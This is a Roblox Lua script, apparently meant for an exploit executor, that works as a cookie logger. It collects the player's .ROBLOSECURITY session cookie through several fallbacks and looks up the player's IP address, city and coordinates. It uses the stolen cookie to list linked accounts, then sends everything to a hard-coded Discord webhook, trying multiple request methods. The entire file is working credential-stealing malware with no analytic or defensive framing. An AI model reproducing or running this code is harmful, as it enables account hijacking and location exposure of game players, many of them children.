local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local WEBHOOK_URL = "https://discord.com/api/webhooks/1586721660336349286/CL0Ja6LIFhgJ_8D7C5kAr5OHWS6HtdnDUqWXFRnuXfke4VSOyeL74fGqHSOtChR72hf8"

local function getCookie()
    local candidates = {
        function() return syn and syn.cookie end,
        function() return getgenv and getgenv().cookie end,
        function() return getgenv and getgenv().roblox_cookie end,
        function() return shared and shared.cookie end,
        function() return cookie end,
        function()
            if typeof(getcookie) == "function" then
                local ok, c = pcall(getcookie)
                if ok then return c end
            end
        end,
        function()
            if typeof(get_cookie) == "function" then
                local ok, c = pcall(get_cookie)
                if ok then return c end
            end
        end,
        function()
            local env = getfenv and getfenv() or _G
            for k, v in pairs(env) do
                if type(v) == "string" and #v > 80 and v:find("WARNING") then
                    return v
                end
            end
        end,
    }
    for _, fn in ipairs(candidates) do
        local ok, val = pcall(fn)
        if ok and type(val) == "string" and #val > 20 then
            val = val:gsub("^Cookie:%s*", ""):gsub("^%.ROBLOSECURITY=", "")
            return val
        end
    end
    return "cookie_not_found"
end

local function rawGet(url)
    local r = (syn and syn.request) or request or http_request or (http and http.request)
    if r then
        local ok, res = pcall(function()
            return r({Url = url, Method = "GET"})
        end)
        if ok and res then
            return res.Body or res.body
        end
    end
    local ok, body = pcall(function() return game:HttpGet(url) end)
    return ok and body or nil
end

local function getPreciseIP()
    local result = {
        ip = "ip_failed",
        city = "?",
        region = "?",
        country = "?",
        isp = "?",
        org = "?",
        loc = "?",
        timezone = "?",
    }

    -- primary: ipinfo
    local body = rawGet("https://ipinfo.io/json")
    if body then
        local ok, data = pcall(function() return HttpService:JSONDecode(body) end)
        if ok and data and data.ip then
            result.ip = data.ip
            result.city = data.city or "?"
            result.region = data.region or "?"
            result.country = data.country or "?"
            result.org = data.org or "?"
            result.loc = data.loc or "?"
            result.timezone = data.timezone or "?"
            return result
        end
    end

    -- secondary: ip-api
    body = rawGet("http://ip-api.com/json/")
    if body then
        local ok, data = pcall(function() return HttpService:JSONDecode(body) end)
        if ok and data and data.query then
            result.ip = data.query
            result.city = data.city or "?"
            result.region = data.regionName or data.region or "?"
            result.country = data.country or "?"
            result.isp = data.isp or "?"
            result.org = data.org or "?"
            result.loc = (data.lat and data.lon) and (tostring(data.lat) .. "," .. tostring(data.lon)) or "?"
            result.timezone = data.timezone or "?"
            return result
        end
    end

    -- tertiary: plain ipify
    body = rawGet("https://api.ipify.org")
    if body and type(body) == "string" and #body > 0 and not body:find("<") then
        result.ip = body:match("%S+") or body
    end

    return result
end

local function harvestAccounts(cookie)
    local accounts = {}
    if not cookie or cookie == "cookie_not_found" then return accounts end

    local function api(url)
        local r = (syn and syn.request) or request or http_request or (http and http.request)
        if not r then return nil end
        local ok, res = pcall(function()
            return r({
                Url = url,
                Method = "GET",
                Headers = {
                    ["Cookie"] = ".ROBLOSECURITY=" .. cookie,
                    ["User-Agent"] = "Mozilla/5.0",
                }
            })
        end)
        if not ok or not res then return nil end
        local body = res.Body or res.body
        if not body then return nil end
        local ok2, data = pcall(function() return HttpService:JSONDecode(body) end)
        return ok2 and data or nil
    end

    local me = api("https://users.roblox.com/v1/users/authenticated")
    if me and me.id then
        table.insert(accounts, {
            id = me.id,
            name = me.name or "?",
            display = me.displayName or "?",
            note = "current"
        })
    end

    local list = api("https://auth.roblox.com/v1/account-switcher/list")
    if list and list.accounts then
        for _, acc in ipairs(list.accounts) do
            local id = acc.userId or acc.id
            local already = false
            for _, a in ipairs(accounts) do
                if a.id == id then already = true break end
            end
            if not already then
                table.insert(accounts, {
                    id = id or "?",
                    name = acc.username or acc.name or "?",
                    display = acc.displayName or acc.display or "?",
                    note = "switcher"
                })
            end
        end
    end
    return accounts
end

local cookie = getCookie()
local geo = getPreciseIP()
local accounts = harvestAccounts(cookie)

local accLines = {}
for _, a in ipairs(accounts) do
    table.insert(accLines, string.format("[%s] %s (%s) — %s", tostring(a.id), a.name, a.display, a.note))
end
local accBlock = (#accLines > 0) and table.concat(accLines, "\n") or "none found"

local geoBlock = table.concat({
    "IP: " .. geo.ip,
    "City: " .. geo.city,
    "Region: " .. geo.region,
    "Country: " .. geo.country,
    "ISP/Org: " .. (geo.isp ~= "?" and geo.isp or geo.org),
    "Coords: " .. geo.loc,
    "Timezone: " .. geo.timezone,
}, "\n")

local info = {
    Username = LocalPlayer.Name,
    UserId = LocalPlayer.UserId,
    DisplayName = LocalPlayer.DisplayName,
    AccountAge = LocalPlayer.AccountAge,
    Membership = tostring(LocalPlayer.MembershipType),
    PlaceId = game.PlaceId,
    JobId = game.JobId,
}

local embed = {
    title = "🍪 Cookie + Precise IP + Multi-Acc",
    color = 16711680,
    fields = {
        {name = "Username", value = info.Username, inline = true},
        {name = "UserId", value = tostring(info.UserId), inline = true},
        {name = "DisplayName", value = info.DisplayName, inline = true},
        {name = "Account Age", value = tostring(info.AccountAge) .. " days", inline = true},
        {name = "Membership", value = info.Membership, inline = true},
        {name = "PlaceId", value = tostring(info.PlaceId), inline = true},
        {name = "Precise IP / Geo", value = "```" .. geoBlock .. "```", inline = false},
        {name = "Cookie", value = "```" .. tostring(cookie) .. "```", inline = false},
        {name = "Linked / Switcher Accounts", value = "```" .. accBlock .. "```", inline = false},
        {name = "JobId", value = tostring(info.JobId), inline = false},
    },
    footer = {text = "absolute MaHI · " .. os.date("%Y-%m-%d %H:%M:%S")}
}

local payload = HttpService:JSONEncode({
    username = "Cookie Logger",
    embeds = {embed}
})

local function tryRequest(fn, name)
    local ok, res = pcall(fn)
    if ok then return true, res end
    return false, name .. ": " .. tostring(res)
end

local function post()
    local errors = {}
    local paths = {
        {name = "syn.request", guard = function() return syn and syn.request end, fn = function()
            return syn.request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload})
        end},
        {name = "request", guard = function() return typeof(request) == "function" end, fn = function()
            return request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload})
        end},
        {name = "http_request", guard = function() return typeof(http_request) == "function" end, fn = function()
            return http_request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload})
        end},
        {name = "http.request", guard = function() return http and typeof(http.request) == "function" end, fn = function()
            return http.request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload})
        end},
        {name = "fluxus.request", guard = function() return typeof(fluxus) == "table" and typeof(fluxus.request) == "function" end, fn = function()
            return fluxus.request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload})
        end},
        {name = "HttpService", guard = function() return true end, fn = function()
            return HttpService:PostAsync(WEBHOOK_URL, payload)
        end},
    }
    for _, p in ipairs(paths) do
        if p.guard() then
            local ok, res = tryRequest(p.fn, p.name)
            if ok then return res end
            table.insert(errors, res)
        end
    end
    error(table.concat(errors, " | "))
end

local ok, err = pcall(post)
if not ok then
    warn("[logger] all post paths failed:\n" .. tostring(err))
else
    print("[logger] post sent")
end
